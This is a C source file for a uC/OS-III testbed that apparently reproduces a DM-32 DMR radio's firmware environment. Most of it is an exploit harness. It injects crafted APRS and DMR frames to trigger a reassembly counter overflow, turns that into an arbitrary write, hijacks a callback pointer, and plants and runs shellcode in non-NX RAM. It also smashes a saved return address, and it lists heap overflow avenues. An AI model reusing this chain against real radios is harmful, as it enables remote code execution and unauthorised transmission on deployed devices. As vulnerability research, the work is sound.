/*
*  uC/OS-III CK803S playground application.
*
*  Milestone 1  : OSInit + OSStart launch the highest-ready task (validates OSStartHighRdy +
*                 OSTaskStkInit building the stock's 68-byte context frame).
*  Milestone 2  : two tasks ping-pong through two semaphores; every A<->B handoff is a full
*                 task-level context switch (OSSched -> OSCtxSw -> `trap 0` -> OS_CPU_TrapHandler),
*                 exercising the reversed frame / stack geometry end to end.
*/

#include  <os.h>
#include  "heap/pool_heap.h"

/* ---- BSP ---- */
extern void  BSP_UART_Puts  (const char *s);
extern void  BSP_UART_PutHex(CPU_INT32U v);
extern void  BSP_TickInit   (CPU_INT32U tick_rate_hz);
#ifdef HW
extern void  BSP_HwInit     (void);      /* real-hardware early init (bsp.c, HW build)                  */
extern void  Lcd_Init       (void);                                              /* lcd.c (HW build)     */
extern void  Lcd_Status     (unsigned char line, const char *s,
                             unsigned short fg, unsigned short bg);
extern void  Rf_Init        (void);                                              /* rf.c (FD6818)        */
extern void  Rf_SetModeDmr  (void);
extern void  Rf_Tune        (CPU_INT32U hz, int dmr);
extern void  Rf_Poll        (void);
extern int   Rf_WaitLock    (CPU_INT32U timeout_ms);
extern CPU_INT32U g_rf_freq_cur, g_rf_lock, g_rf_rssi_raw, g_rf_noise, g_rf_freq_req, g_rf_dmr;
extern CPU_INT32S g_rf_rssi_dbm;
extern void  Hrc_DmrInit    (void);                                              /* hrc_rx.c (HR-C7000)  */
extern void  Hrc_RxPoll     (void);
extern CPU_INT32U g_hrc_work_mode, g_rx_deframe, g_rx_data_bursts, g_rx_int_events;
extern void (*g_uart_idle_hook)(void);                                           /* bsp.c                */
#define LCD_NAVY   0x0208u
#define LCD_WHITE  0xFFFFu
#define LCD_GREEN  0x07E0u
#define LCD_CYAN   0x07FFu
#define LCD_YELLOW 0xFFE0u
#define LCD_S(line, s, fg)  Lcd_Status((line), (s), (fg), LCD_NAVY)
#else
#define LCD_S(line, s, fg)  do { } while (0)
#endif

/* ---- stock segment bump allocator (POOL/HEAP/NONE) model: static arena + self-test ----
 * Faithful layout: the stock's default-segment PCB sits IMMEDIATELY AFTER its managed region
 * (region [0x42a00,0x45200), PCB @0x45200). Mirror that by placing the descriptor right after the
 * region bytes, so a top-of-heap overflow reaches the PCB exactly as on the radio. */
#define  APP_HEAP_SIZE   4096u
typedef struct { ph_u8 region[APP_HEAP_SIZE]; pool_seg_t pcb; } app_heap_area_t;
static  app_heap_area_t AppArea __attribute__((aligned(8)));
#define  AppSeg   (AppArea.pcb)
static  pool_seg_t AppChild1;         /* child segments carved from the default heap (Mem_SegCreate) */
static  pool_seg_t AppChild2;

static  void  AppHeapSelfTest (void)
{
    void   *a, *b, *c;
    int     ok;
    ph_u32  rem;

    BSP_UART_Puts("\n---- stock segment BUMP allocator model (reversed from the stock) ----\n");
    Pool_SegInit(&AppSeg, AppArea.region, APP_HEAP_SIZE, HEAP_MAGIC);
    Pool_Dump(&AppSeg, "init");
    BSP_UART_Puts("  region_end="); BSP_UART_PutHex((CPU_INT32U)(AppArea.region + APP_HEAP_SIZE));
    BSP_UART_Puts(" &PCB=");        BSP_UART_PutHex((CPU_INT32U)&AppArea.pcb);
    BSP_UART_Puts("  (PCB immediately after region, as on the stock -> top-of-heap overflow reaches it)\n");

    a = Pool_Alloc(&AppSeg, 32u, 4u);
    b = Pool_Alloc(&AppSeg, 48u, 4u);
    c = Pool_Alloc(&AppSeg, 16u, 4u);
    BSP_UART_Puts("  alloc a=");  BSP_UART_PutHex((CPU_INT32U)a);
    BSP_UART_Puts(" b=");         BSP_UART_PutHex((CPU_INT32U)b);
    BSP_UART_Puts(" c=");         BSP_UART_PutHex((CPU_INT32U)c);
    BSP_UART_Puts("\n  b-a=");    BSP_UART_PutHex((CPU_INT32U)((ph_u8 *)b - (ph_u8 *)a));
    BSP_UART_Puts(" c-b=");       BSP_UART_PutHex((CPU_INT32U)((ph_u8 *)c - (ph_u8 *)b));
    BSP_UART_Puts("  (== payload sizes: blocks are CONTIGUOUS, no inline headers)\n");
    Pool_Dump(&AppSeg, "after 3 allocs");

    rem = Pool_RemSizeGet(&AppSeg, 4u, &ok);
    BSP_UART_Puts("  Pool_RemSizeGet ok="); BSP_UART_PutHex((CPU_INT32U)ok);
    BSP_UART_Puts(" free=");                BSP_UART_PutHex(rem);
    BSP_UART_Puts("\n");

    /* Hierarchical topology (stock Mem_SegCreate @0x306b094): carve child POOL segments out of the
     * default heap's bump pointer. Children are carved sequentially -> physically adjacent regions. */
    BSP_UART_Puts("\n  -- sub-segments carved from the default heap (Mem_SegCreate) --\n");
    (void)Pool_SegCreate(&AppSeg, &AppChild1, 256u, 4u);
    (void)Pool_SegCreate(&AppSeg, &AppChild2, 256u, 4u);
    Pool_Dump(&AppChild1, "child1 (POOL, carved)");
    Pool_Dump(&AppChild2, "child2 (POOL, carved)");
    BSP_UART_Puts("    child1 region-info: addr="); BSP_UART_PutHex((CPU_INT32U)AppChild1.addr);
    BSP_UART_Puts(" end=");                         BSP_UART_PutHex((CPU_INT32U)AppChild1.end);
    BSP_UART_Puts(" size=");                        BSP_UART_PutHex(AppChild1.size_info);
    BSP_UART_Puts("  (end=addr+size-1 @desc +0x18/+0x1c/+0x28 -- BOOKKEEPING; the live alloc bound is free@0x44)\n");
    BSP_UART_Puts("    child2.base - child1.base = ");
    BSP_UART_PutHex((CPU_INT32U)((ph_u8 *)AppChild2.base - (ph_u8 *)AppChild1.base));
    BSP_UART_Puts("  (carved sequentially -> adjacent; a child overflow reaches the next child)\n");
    BSP_UART_Puts("    parent free after carving = "); BSP_UART_PutHex(AppSeg.free);
    BSP_UART_Puts("  (parent bump consumed both child regions)\n");
    {
        void *ca = Pool_Alloc(&AppChild1, 32u, 4u);
        BSP_UART_Puts("    alloc from child1 = "); BSP_UART_PutHex((CPU_INT32U)ca);
        BSP_UART_Puts("  (bump within child1's carved region)\n");
    }
    BSP_UART_Puts("    descriptor list (head->next, by base): ");
    {
        pool_seg_t *p = Pool_SegListHead();
        CPU_INT32U  n = 0u;
        while ((p != (pool_seg_t *)0) && (n < 8u)) {
            BSP_UART_PutHex((CPU_INT32U)p->base); BSP_UART_Puts(" ");
            p = p->next; n++;
        }
        BSP_UART_Puts("\n    (SegClr/destroy splices a descriptor out via next/prev @+0x08/+0x0c)\n");
    }

    /* There is NO per-block free. The only "free" is clearing the whole segment. */
    Pool_SegClr(&AppSeg);
    Pool_Dump(&AppSeg, "after whole-segment clear");
    rem = Pool_RemSizeGet(&AppSeg, 4u, &ok);
    BSP_UART_Puts("  after clear: RemSizeGet ok="); BSP_UART_PutHex((CPU_INT32U)ok);
    BSP_UART_Puts("  (NONE magic rejected)\n");

    BSP_UART_Puts("  magics: POOL="); BSP_UART_PutHex(POOL_MAGIC);
    BSP_UART_Puts(" HEAP=");          BSP_UART_PutHex(HEAP_MAGIC);
    BSP_UART_Puts(" NONE=");          BSP_UART_PutHex(NONE_MAGIC);
    BSP_UART_Puts("\n  NOTE (exploitation surface): no inline metadata / free list -> no glibc unlink,\n");
    BSP_UART_Puts("  no per-block free (no UAF/double-free). The reachable avenues are:\n");
    BSP_UART_Puts("   1) mid-region overflow -> ADJACENT OBJECT's data (same segment).\n");
    BSP_UART_Puts("   2) cross-segment overflow -> the NEXT carved child region (adjacent segments).\n");
    BSP_UART_Puts("   3) top-of-segment overflow -> the PCB (cur/free) -> redirect the next alloc.\n");
    BSP_UART_Puts("   4) overflow landing on a descriptor -> corrupt cur/free/magic (redirect next alloc) or\n");
    BSP_UART_Puts("      next/prev (write-what-where via the SegClr splice). addr/end/size@0x18-0x28 are\n");
    BSP_UART_Puts("      bookkeeping, NOT consulted by the bump bounds (which use free@0x44).\n");
    BSP_UART_Puts("  All conditional/layout-dependent; none is a generic allocator primitive.\n");
    BSP_UART_Puts("---- heap self-test done ----\n");
}

/*
*  Executable-RAM (no-NX) audit: write a 2-instruction CK803 stub into a STACK buffer and call it.
*  Stub halfwords: 0x30AB = `movi r0,0xAB`, 0x783C = `rts` -> returns 0xAB in r0 if RAM is executable.
*  CK803S is nommu (QEMU e804/nommu path) so there is no page-level NX; this confirms stack-resident
*  shellcode runs in the testbed (QEMU re-translates on write; real HW needs an I-cache flush).
*/
static  int  AppExecProbe (void)
{
    volatile CPU_INT32U code[2];
    int (*fn)(void);
    code[0] = 0x783C30ABu;             /* LE halfwords: [0]=0x30AB movi r0,0xAB  [1]=0x783C rts */
    code[1] = 0x783C30ABu;
    fn = (int (*)(void))(void *)&code[0];
    return fn();                        /* execute from the stack                                */
}

static  void  AppDumpTcbLayout (void)
{
    BSP_UART_Puts("\n---- OS_TCB layout (fidelity check vs stock NamePtr@+0x34) ----\n");
    BSP_UART_Puts("  sizeof(OS_TCB)   = "); BSP_UART_PutHex((CPU_INT32U)sizeof(OS_TCB));   BSP_UART_Puts("\n");
    BSP_UART_Puts("  offsetof StkPtr  = "); BSP_UART_PutHex((CPU_INT32U)__builtin_offsetof(OS_TCB, StkPtr));  BSP_UART_Puts("  (stock: 0x00)\n");
    BSP_UART_Puts("  offsetof NamePtr = "); BSP_UART_PutHex((CPU_INT32U)__builtin_offsetof(OS_TCB, NamePtr)); BSP_UART_Puts("  (stock: 0x34)\n");
}

/* ====================================================================================================
 *  EXPLOIT HARNESS: a `cds` data task + an attacker task driving bug#1 (APRS) and bug#2 (DMR reassembly)
 *  through the RX shim (frames look like decoded modem output), with the crash-capture oracle reporting
 *  PC control. TX is shimmed (captured, not emitted). This is the Open25-style harness re-homed on the
 *  stock's native uC/OS-III, for exploit development close to the real environment.
 * ==================================================================================================== */
#include "rx_shim.h"
#include "tx_shim.h"
#include "aprs.h"
#include "reasm.h"
#include "cds_task.h"
#include "defcb.h"
#include "dbglink.h"

#define  CDS_PRIO     10u             /* cds: higher prio -> drains each injected frame immediately   */
#define  ATK_PRIO     11u             /* attacker: lower prio                                         */
#define  SVC_PRIO     12u             /* deferred-callback drain task (lowest)                         */
#define  HARNESS_STK  512u

static  CPU_STK  SvcStk[HARNESS_STK];
static  OS_TCB   SvcTcb;
static  CPU_STK  CdsStk[HARNESS_STK];
static  OS_TCB   CdsTcb __attribute__((section(".stock_cdstcb")));   /* pinned at the stock TCB addr 0x3a298 */
/* the "event" flag group (0x3a270) must fit the 0x28 gap below the TCB, as on the stock. */
_Static_assert(sizeof(OS_FLAG_GRP) <= 0x28u, "OS_FLAG_GRP too big: event grp @0x3a270 overlaps cds TCB @0x3a298");
static  CPU_STK  AtkStk[HARNESS_STK];
static  OS_TCB   AtkTcb;

#ifndef DBGLINK
/* ret2shellcode demo state: g_sc is an executable-RAM scratch buffer (nommu -> executable; mirrors the
 * stock's scratch plant addr in lc_shellcode.py); g_sc_mark is the word the injected code writes so the
 * C side can confirm "attacker code ran". sc_blob/sc_blob_end bound the assembled payload (shellcode.S). */
static  CPU_INT32U  g_sc[8];                       /* 32 bytes, word-aligned, executable (no-NX)         */
static  CPU_INT32U  g_sc_mark;
extern  const CPU_INT08U  sc_blob[];
extern  const CPU_INT08U  sc_blob_end[];
#endif

static  void  AppDie (const char *where, OS_ERR err)
{
    BSP_UART_Puts("\n!! ERR at "); BSP_UART_Puts(where);
    BSP_UART_Puts(" code="); BSP_UART_PutHex((CPU_INT32U)err); BSP_UART_Puts("\n");
    for (;;) { }
}

#ifndef DBGLINK
/* ret2func target: if bug#1 redirects the saved return address here, control-flow hijack is proven. It
 * also keys the (shimmed) transmitter -- the full chain: shimmed RX -> APRS overflow -> saved r15 ->
 * arbitrary PC -> TX (captured, not emitted). Jumping to a REAL function proves control regardless of
 * how QEMU handles a wild fetch (the crash-capture oracle still catches wild jumps when they fault). */
static  void  Pwned (void)
{
    BSP_UART_Puts("\n########## PWNED: bug#1 control-flow hijack ##########\n");
    BSP_UART_Puts("  addAprsRecord's overflow redirected the return address into Pwned().\n");
    TxShim_KeyTx(1u);                             /* exploit reaches the transmitter (captured)        */
    BSP_UART_Puts("######################################################\n");
    for (;;) { }                                  /* hijacked -- halt                                  */
}

/* bug#2 control-flow target: reached when the arbitrary write sets the deferred-callback fn-ptr and the
 * drain task calls it. Returns cleanly (a function-pointer call, not a smashed frame) -> non-fatal, so
 * the bug#1 demo can still run afterward. */
static  void  Pwned2 (CPU_INT32U arg)
{
    BSP_UART_Puts("\n########## PWNED2: bug#2 control-flow hijack ##########\n");
    BSP_UART_Puts("  bug#2 arbitrary write set the deferred-callback fn-ptr -> the drain task called Pwned2.\n");
    BSP_UART_Puts("  arg="); BSP_UART_PutHex(arg);
    BSP_UART_Puts("  -- keying TX:\n");
    TxShim_KeyTx(2u);
    BSP_UART_Puts("######################################################\n");
}

static  void  AppAttackTask (void *p_arg)
{
    OS_ERR      err;
    CPU_INT08U  frag[22];
    CPU_INT08U  rec[160];
    CPU_INT32U  i, j;

    (void)p_arg;
    BSP_TickInit(OS_CFG_TICK_RATE_HZ);                 /* arm the tick so OSTimeDly works             */
    OSTimeDly(50u, OS_OPT_TIME_DLY, &err);             /* let cds come up                             */

    /* ---- benign baseline: a short APRS record returns normally ---- */
    BSP_UART_Puts("\n==== HARNESS: benign APRS record (len 40) ====\n");
    for (i = 0u; i < 40u; i++) { rec[i] = (CPU_INT08U)('A' + (i % 26u)); }
    RxShim_Inject(RX_APRS, 0u, rec, 40u);
    OSTimeDly(20u, OS_OPT_TIME_DLY, &err);

    /* ---- bug#2 (DMR reassembler): march the uncapped counter past the 810-byte buffer so it
     *      overwrites ITSELF -> attacker-controlled counter = arbitrary write (non-fatal demo) ---- */
    BSP_UART_Puts("\n==== HARNESS: bug#2 DMR reassembler -- 37 fragments (burst 10, fragsize 22) ====\n");
    for (i = 0u; i < 37u; i++) {
        for (j = 0u; j < 22u; j++) { frag[j] = (CPU_INT08U)(0x10u + j); }
        if (i == 36u) { frag[18]=0xefu; frag[19]=0xbeu; frag[20]=0xadu; frag[21]=0xdeu; } /* ->counter=0xdeadbeef */
        RxShim_Inject(RX_DMR_LC, 10u, frag, 22u);
    }
    OSTimeDly(30u, OS_OPT_TIME_DLY, &err);
    BSP_UART_Puts("  g_cds_reasm.counter after the march = "); BSP_UART_PutHex(g_cds_reasm.counter);
    BSP_UART_Puts("\n  -> ~0xdeadbeef+22 means the counter SELF-HIJACKED: the next write targets\n");
    BSP_UART_Puts("     buffer+counter = an ARBITRARY WRITE (bug#2 write-what-where, proven non-fatally).\n");

    /* ---- bug#2 WEAPONIZED: arbitrary write -> deferred-callback fn-ptr -> drain calls it (non-fatal) ---- */
    BSP_UART_Puts("\n==== HARNESS: bug#2 WEAPONIZED -- arbitrary write -> deferred-callback fn-ptr ====\n");
    {
        CPU_INT32U p = (CPU_INT32U)&Pwned2;       /* the chosen callback                               */
        CPU_INT08U pb[4];
        pb[0]=(CPU_INT08U)(p&0xffu); pb[1]=(CPU_INT08U)((p>>8)&0xffu);
        pb[2]=(CPU_INT08U)((p>>16)&0xffu); pb[3]=(CPU_INT08U)((p>>24)&0xffu);
        BSP_UART_Puts("  bug#2 arb-write: &Pwned2="); BSP_UART_PutHex(p);
        BSP_UART_Puts(" -> g_defcb.slot[0].fn@"); BSP_UART_PutHex((CPU_INT32U)&g_defcb.slot[0].fn); BSP_UART_Puts("\n");
        g_defcb.slot[0].arg = 0xC0DEu;
        Reasm_ArbWrite(&g_cds_reasm, (CPU_INT32U)&g_defcb.slot[0].fn, pb, 4u);  /* the primitive (self-hijack proven above) */
    }
    OSTimeDly(40u, OS_OPT_TIME_DLY, &err);        /* let the svc drain task call the hijacked fn-ptr   */

    /* ---- bug#2 -> ret2SHELLCODE: plant INJECTED CK803 code in RAM via the arb-write, then point the
     *      deferred-callback fn-ptr at it -> drain EXECUTES attacker-delivered code. This is the full
     *      arbitrary-code-execution primitive, enabled by no-NX (nommu). Mirrors stock lc_shellcode.py:
     *      plant at a scratch RAM address, then overwrite a fn-ptr. Non-fatal (payload rts's back). ---- */
    BSP_UART_Puts("\n==== HARNESS: bug#2 -> ret2SHELLCODE (inject + execute code, no-NX) ====\n");
    {
        CPU_INT32U  sclen  = (CPU_INT32U)(sc_blob_end - sc_blob);
        CPU_INT32U  scaddr = (CPU_INT32U)&g_sc[0];
        CPU_INT08U  fp[4];

        g_sc_mark = 0u;
        /* 1) plant the assembled payload into executable RAM using bug#2's write-what-where primitive */
        Reasm_ArbWrite(&g_cds_reasm, scaddr, sc_blob, sclen);
        BSP_UART_Puts("  planted "); BSP_UART_PutHex(sclen);
        BSP_UART_Puts(" bytes of CK803 payload at "); BSP_UART_PutHex(scaddr); BSP_UART_Puts("\n");
        /* 2) point the deferred-callback fn-ptr at the planted code; arg = &g_sc_mark (payload writes it) */
        g_defcb.slot[0].arg = (CPU_INT32U)&g_sc_mark;
        fp[0]=(CPU_INT08U)(scaddr&0xffu);        fp[1]=(CPU_INT08U)((scaddr>>8)&0xffu);
        fp[2]=(CPU_INT08U)((scaddr>>16)&0xffu);  fp[3]=(CPU_INT08U)((scaddr>>24)&0xffu);
        Reasm_ArbWrite(&g_cds_reasm, (CPU_INT32U)&g_defcb.slot[0].fn, fp, 4u);
    }
    OSTimeDly(40u, OS_OPT_TIME_DLY, &err);        /* drain calls the planted shellcode                  */
    BSP_UART_Puts("  g_sc_mark after drain = "); BSP_UART_PutHex(g_sc_mark);
    BSP_UART_Puts((g_sc_mark == 0x5cu)
        ? "  -> INJECTED SHELLCODE EXECUTED (full arbitrary code exec via bug#2 + no-NX)\n"
        : "  -> payload did not run (mark unchanged)\n");

    /* ---- bug#1 (addAprsRecord): oversized RAMP record -> wild return -> crash-capture oracle ----
     * record[i]=i, so whatever bytes land on the saved r15 form the (wild) return address. With the
     * QEMU accuracy fix (unassigned access -> EXCP_CSKY_DATA_ABORT), the wild fetch now vectors to the
     * fault handler and the oracle reports EPC = those bytes -> reveals the exact buffer->r15 offset.
     * (ret2func control was shown separately via Pwned(); referenced to keep it linked.) */
    if (0) { Pwned(); }                                /* keep Pwned() linked / documented             */
    BSP_UART_Puts("\n==== HARNESS: bug#1 addAprsRecord -- oversized ramp record -> crash oracle ====\n");
    BSP_UART_Puts("  record[i]=i; the saved r15 becomes the bytes at its offset; oracle prints EPC.\n");
    for (i = 0u; i < 160u; i++) { rec[i] = (CPU_INT08U)i; }
    RxShim_Inject(RX_APRS, 0u, rec, 160u);             /* cds -> addAprsRecord -> wild return -> FAULT */
    OSTimeDly(50u, OS_OPT_TIME_DLY, &err);
    BSP_UART_Puts("  (no fault captured -- r15 offset exceeds 160; raise the record length)\n");
    for (;;) { OSTimeDly(1000u, OS_OPT_TIME_DLY, &err); }
}
#endif /* !DBGLINK */

#ifdef HW
/* ====================================================================================================
 *  LCD UI task -- a radio-style status screen driven by the live RX/TX activity counters, so the operator
 *  (blind without this) can see the port is alive and whether frames are being received / transmitted.
 *  This is a DISPLAY facility over the real counters, not an RF receiver: it reflects frames that actually
 *  reached the cds data task (over the dbglink inject path, or -- once wired -- the real modem). Lowest prio.
 * ==================================================================================================== */
extern CPU_INT32U  g_cds_rx_frames;      /* cds_task.c */
extern CPU_INT32U  g_cds_aprs;
extern CPU_INT32U  g_cds_dmr;
extern void        Lcd_Text (unsigned short x, unsigned short y, const char *s,
                             unsigned short fg, unsigned short bg, unsigned char sc);

static char *Ui_U32 (char *p, CPU_INT32U v)          /* append decimal, return new end */
{
    char tmp[10]; int n = 0;
    if (v == 0u) { *p++ = '0'; return p; }
    while (v != 0u) { tmp[n++] = (char)('0' + (v % 10u)); v /= 10u; }
    while (n != 0) { *p++ = tmp[--n]; }
    return p;
}
static char *Ui_Str (char *p, const char *s) { while (*s) { *p++ = *s++; } return p; }

CPU_INT32U  g_ui_beats;                   /* peekable: Ui_Refresh call count -> proves the UI is live */

/* Ui_Refresh -- redraw the radio-style status screen from the live counters. Called from the dbglink
 * command loop BETWEEN commands (never mid-byte, so no serial RX is dropped). A separate low-prio task
 * can't work here: BSP_UART_Getc busy-polls, so the dbglink task never yields to a lower task, and the
 * HW OS-tick ISR is unproven -- so we drive the UI cooperatively from the one task that owns the idle. */
/* append "MMM.kkk" MHz from a Hz value (e.g. 146520000 -> "146.520") */
static char *Ui_Freq (char *p, CPU_INT32U hz)
{
    CPU_INT32U mhz = hz / 1000000u, khz = (hz % 1000000u) / 1000u;
    p = Ui_U32(p, mhz); *p++ = '.';
    if (khz < 100u) { *p++ = '0'; } if (khz < 10u) { *p++ = '0'; }
    p = Ui_U32(p, khz);
    return p;
}

void  Ui_Refresh (void)
{
    char   buf[26];
    char  *p;
    const tx_capture_t *tx = TxShim_Get();

    Rf_Poll();                            /* read FD6818 lock/RSSI/noise; retune if g_rf_freq_req changed */

    if (g_ui_beats == 0u) {               /* first call: paint the static line once */
        Lcd_Status(2u, (g_rf_dmr ? "MODE: DMR" : "MODE: FM"), LCD_CYAN, LCD_NAVY);
    }

    p = Ui_Str(buf, "F "); p = Ui_Freq(p, g_rf_freq_cur);
    p = Ui_Str(p, g_rf_lock ? "  LK" : "  --"); *p = 0;
    Lcd_Status(3u, buf, g_rf_lock ? LCD_GREEN : LCD_YELLOW, LCD_NAVY);

    p = Ui_Str(buf, "RX FRAMES: "); p = Ui_U32(p, g_cds_rx_frames); *p = 0;
    Lcd_Status(4u, buf, LCD_GREEN, LCD_NAVY);

    p = Ui_Str(buf, "APRS ");  p = Ui_U32(p, g_cds_aprs);
    p = Ui_Str(p, "  DMR ");   p = Ui_U32(p, g_cds_dmr); *p = 0;
    Lcd_Status(5u, buf, LCD_WHITE, LCD_NAVY);

    p = Ui_Str(buf, "RSSI ");
    { CPU_INT32S d = g_rf_rssi_dbm; if (d < 0) { *p++ = '-'; d = -d; } p = Ui_U32(p, (CPU_INT32U)d); }
    p = Ui_Str(p, " N"); p = Ui_U32(p, g_rf_noise); *p = 0;
    Lcd_Status(6u, buf, LCD_WHITE, LCD_NAVY);

    (void)tx;
    p = Ui_Str(buf, "DFRM "); p = Ui_U32(p, g_rx_deframe);
    p = Ui_Str(p, " DAT "); p = Ui_U32(p, g_rx_data_bursts); *p = 0;
    Lcd_Status(7u, buf, LCD_YELLOW, LCD_NAVY);

    Lcd_Status(8u, (g_ui_beats & 1u) ? "DBGLINK UP  *" : "DBGLINK UP", LCD_CYAN, LCD_NAVY);
    g_ui_beats++;                         /* observable over dbglink peek */
}
#endif /* HW */

int  main (void)
{
    OS_ERR  err;

#ifdef HW
    /* real hardware only: set the debug UART baud + boot GPIO before the first print. Clock/flash-XIP
     * are already up (boot ROM) -- the stock firmware doesn't program them either (see PORT_TO_HARDWARE.md). */
    BSP_HwInit();
    Lcd_Init();                          /* panel up: shows "UC/OS PORT" + "LCD OK" so we are not blind  */
    LCD_S(4u, "BOOTING", LCD_CYAN);
    Rf_Init();                           /* FD6818 RF front-end up (synth + RSSI)                        */
    Rf_SetModeDmr();                     /* FD6818 into DMR (feeds the HR-C7000 baseband)                */
    Rf_Tune(g_rf_freq_req, 1);           /* tune the default RX frequency, DMR bandwidth                 */
    LCD_S(5u, Rf_WaitLock(30u) ? "SYNTH LOCK" : "NO LOCK", LCD_CYAN);
    Hrc_DmrInit();                       /* HR-C7000 into DMR RX (polled)                                */
    g_uart_idle_hook = Hrc_RxPoll;       /* poll for received bursts continuously (no IRQ)               */
#endif
    BSP_UART_Puts("\n==== uC/OS-III CK803S  --  DM-32 EXPLOIT TESTBED ====\n");
    AppHeapSelfTest();
    AppDumpTcbLayout();
    BSP_UART_Puts("\n---- executable-RAM (no-NX) audit ----\n");
    BSP_UART_Puts("  stack stub returned "); BSP_UART_PutHex((CPU_INT32U)AppExecProbe());
    BSP_UART_Puts("  (expect 0xAB -> stack is executable; CK803S nommu, no NX)\n");

    BSP_UART_Puts("\nOSInit...\n");
    OSInit(&err);                         if (err != OS_ERR_NONE) { AppDie("OSInit", err); }
    OS_CPU_ISR_TblInit();
    RxShim_Init();
    TxShim_Init();
    Defcb_Init();

    OSTaskCreate(&SvcTcb, "svc", SvcTask, (void *)0, SVC_PRIO,
                 &SvcStk[0], HARNESS_STK/10u, HARNESS_STK, 0u, 0u, (void *)0,
                 (OS_OPT_TASK_STK_CHK | OS_OPT_TASK_STK_CLR), &err);
    if (err != OS_ERR_NONE) { AppDie("TaskCreate svc", err); }

    OSTaskCreate(&CdsTcb, "cds", CdsTask, (void *)0, CDS_PRIO,
                 &CdsStk[0], HARNESS_STK/10u, HARNESS_STK, 0u, 0u, (void *)0,
                 (OS_OPT_TASK_STK_CHK | OS_OPT_TASK_STK_CLR), &err);
    if (err != OS_ERR_NONE) { AppDie("TaskCreate cds", err); }
#ifdef DBGLINK
    /* Interactive build: the host (host/dbglink.py) drives the bugs over the UART command channel,
     * instead of the scripted AppAttackTask. SvcTask (drain) + CdsTask (dispatch) are still present. */
    DbgLink_Init();
    OSTaskCreate(&AtkTcb, "dbglink", DbgLink_Task, (void *)0, ATK_PRIO,
                 &AtkStk[0], HARNESS_STK/10u, HARNESS_STK, 0u, 0u, (void *)0,
                 (OS_OPT_TASK_STK_CHK | OS_OPT_TASK_STK_CLR), &err);
    if (err != OS_ERR_NONE) { AppDie("TaskCreate dbglink", err); }
    LCD_S(4u, "RUNNING  DBGLINK UP", LCD_GREEN);
    BSP_UART_Puts("OSStart (cds data task + dbglink command channel)...\n");
#else
    OSTaskCreate(&AtkTcb, "attack", AppAttackTask, (void *)0, ATK_PRIO,
                 &AtkStk[0], HARNESS_STK/10u, HARNESS_STK, 0u, 0u, (void *)0,
                 (OS_OPT_TASK_STK_CHK | OS_OPT_TASK_STK_CLR), &err);
    if (err != OS_ERR_NONE) { AppDie("TaskCreate attack", err); }
    LCD_S(4u, "RUNNING  ATTACK DEMO", LCD_GREEN);
    BSP_UART_Puts("OSStart (cds data task + attacker)...\n");
#endif
    OSStart(&err);
    AppDie("OSStart-returned", err);
    return 0;
}
